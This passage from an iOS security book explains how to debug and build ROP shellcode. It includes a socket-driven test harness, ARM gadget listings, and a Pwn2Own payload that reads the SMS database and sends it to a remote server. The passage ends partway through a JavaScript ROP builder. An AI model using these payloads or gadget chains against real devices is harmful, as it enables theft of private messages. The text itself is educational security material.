
for MobileSafari) on a factory phone is looking at the crash reports obtained through iTunes.

Debugging a ROP payload is by itself tricky, let alone when the only debugging capability you have are crash logs. To ease this problem and grant some degree of debugging capabilities, it is desirable to have a testing application that enables you to verify the proper functioning of your shellcode.

The following testing harness is pretty simple. You create a server that receives a payload and executes it. The core component is shown here:

```
void restoreStack()
{
    __asm__ __volatile__("mov sp, %0\t\n"
        "mov pc, %1"
        :
        : "r"(stack_pointer), "r"(ip + 0x14)
        );
}
//WARNING: if any code is added to read_and_exec the 'ip + 0x14'
has to be recalculated
int read_and_exec(int s)
{
    int n, length;
    unsigned int restoreStackAddr = &restoreStack;

    fprintf(stderr, "Reading length... ");
    if ((n = recv(s, &length, sizeof(length), 0)) != sizeof(length)) {
        if (n < 0)
            perror("recv");
        else {
            fprintf(stderr, "recv: short read\n");
            return -1;
        }
    }

    fprintf(stderr, "%d\n", length);
    void *payload = malloc(length + 1);
    if (payload == NULL)
        perror("Unable to allocate the buffer\n");

    fprintf(stderr, "Sending address of restoreStack function\n");

    if (send(s, &restoreStackAddr, sizeof(unsigned int), 0) == -1)
        perror("Unable to send the restoreStack function address");

    fprintf(stderr, "Reading payload... ");
    if ((n = recv(s, payload, length, 0)) != length) {
        if (n < 0)
            perror("recv");
        else {
            fprintf(stderr, "recv: short read\n");
            return -1;
        }
    }
__asm__ __volatile__ ("mov $1, pc\n\t"
    "mov $0, sp\n\t"
    : "=r"(stack_pointer), "=r"(ip)
);
__asm__ __volatile__ ("mov sp, $0\n\t"
    "pop {r0, r1, r2, r3, r4, r5, r6, pc}"
    :
    : "r"(payload)
);
//the payload jumps back here
stack_pointer = ip = 0;
free(payload);
return 0;
}
```

The vital parts of this code are the assembly snippets. The first one in the read_and_exec function stores the stack pointer and the instruction pointer of the function in two variables before executing the shellcode. This allows the application to restore the execution after the payload is executed instead of just crashing.

The second assembly snippet of the function effectively runs the ROP payload. It changes the stack pointer so that it points to the heap buffer containing the shellcode and then it pops a number of registers, including the instruction pointer, from the shellcode. At this point the ROP payload is running. These actions are normally the job of the exploit.

The assembly snippet in restoreStack makes sure that the instruction pointer and the stack pointer of the read_and_exec function are restored after the payload is done. This is achieved by sending back to the client the address of the restoreStack function. The client, a Python script, appends the address of the function at the end of the payload so that the execution could potentially resume if the ROP payload ends with a reset of the instruction pointer.

The full source code for both the client and the server are available on this book's website at www.wiley.com/go/ioshackershandbook.

When testing a payload, it is very important to take into consideration the differences between the sandbox profile of the testing application and the profile of the target application. In general, you can expect to have the same sandbox profile for the testing application and an App Store application. (See Chapter 5 for more information about sandbox profiles.)

Unfortunately, that is not the case for most of the system executables. In fact, they tend to have more permissive profiles. This might result in failed function invocations when testing the payload with the test harness.

Finally, as long as the ROP gadgets come from system libraries, it is always possible to tweak the testing harness to link against the specific library. Unfortunately, if the selected gadgets reside inside the main binary, it is not possible to debug it using this methodology.

## Examples of ROP Shellcode on iOS

In this section we show and comment on two typical examples of ROP shellcodes on iOS.

The first payload was used for the PWN20WN competition in 2010 to exfiltrate the content of the SMS database, and it is a good example of ROP-only shellcode.

iOS prior to 4.3.4. It was used as part of the jailbreakme.com v3 exploit for iOS prior to 4.3.4. It is a great example of how to minimize ROP payload and use it as a pivot to trigger a kernel vulnerability.

### Exfiltrate File Content Payload

This payload is based on binaries from iOS 3.1.3 for iPhone 3GS. The first thing that it does is gain control of the stack pointers and various other registers. In fact, at the beginning of the shellcode execution, the only register under the attacker’s control was r0, which pointed to a 40-byte-long buffer:

```
// 3298d162      6a07      ldr  r7, [r0, #32]
// 3298d164      f8d0d028  ldr.w  sp, [r0, #40]
// 3298d168      6a40      ldr  r0, [r0, #36]
// 3298d16a      4700      bx   r0
```

Knowing that r0 and its content are under an attacker’s control, the payload sets r7 to point to another attacker-controlled location that will pose as a stack frame. The stack pointer points to arbitrary memory because it is past the 40 bytes under attacker control, therefore the attacker needs another gadget to set it properly.

This is achieved by storing the address 0x328c23ee into r0, which is called in the last instruction. The second gadget looks like this:

```
// 328c23ee      f1a7d000  sub.w  sp, r7, #0
// 328c23f2      bd80      pop  {r7, pc}
```

This effectively moves the content of r7 into the stack pointer and thus sets the stack to an attacker-controlled location. From here on the instruction pointer is retrieved from the ROP payload supplied by the attacker.

The rest of the payload performs the following operations, written in pseudo-C:

```
AudioServicesPlaySystemSound(0xffffff);
int fd = open("/private/var/mobile/Library/SMS/sms.db", O_RDONLY);
int sock = socket(PF_INET, SOCK_STREAM, 0);
struct sockaddr_in address;
connect(sock, address, sizeof(address));
struct stat buf;
stat("/private/var/mobile/Library/SMS/sms.db", &buf);
void *file = mmap(0, buf.st_size, PROT_READ, MAP_PRIVATE, fd, 0);
write(sock, file, buf.st_size);
sleep(1);
exit(0);
```

The first call is not strictly related to the payload itself. In fact, it is only used to make the phone vibrate for debugging purposes. From there on both the SMS database and a socket are opened. Then, to obtain the size of the file, stat() is called.

To be able to send the file, it is mapped in-memory using mmap(). Later on, the file is sent to the remote server. At this point something interesting happens in that the attacker is forced to call sleep() before closing the application. This is necessary because otherwise the connection to the remote server might be closed before the entire file is sent.

Of course, any programmer might notice that the correct way of sending the file would have been to have a loop sending small chunks one by one until the end of the file. The issue is that writing loops using ROP is not an easy task unless a ROP compiler, as outlined in the section “Automating ROP Payload Construction,” is used. This is also a clear sign that the payload was written by hand.

Before showing the rest of the payload, you need to understand that in this specific example, the attacker knows the address of the fake stack pointer and therefore can easily address and store data structures relative to the fake stack pointer. The rest of the payload, along with comments, is shown in the following code. The execution begins at the address pointed by the ROP values array at line 3a (0x329864a1) in the stealFile_rop_3_1_3_gs function:

```
function stealFile_rop_3_1_3_gs(sp) {
    var ropvalues = Array(244);
    function sockaddr_in(ip, port) {
    var a = String.fromCharCode(0x210); // sin_family=AF_INET, sin_len=16
    var b = String.fromCharCode(((ip[1]&255)<<8)+(ip[0]&255));
    var c = String.fromCharCode(((ip[3]&255)<<8)+(ip[2]&255));
    var p = String.fromCharCode(((port>>8)&0xff)+((port&0xff)<<8));
    var fill = String.fromCharCode(0);
    fill += fill;
```
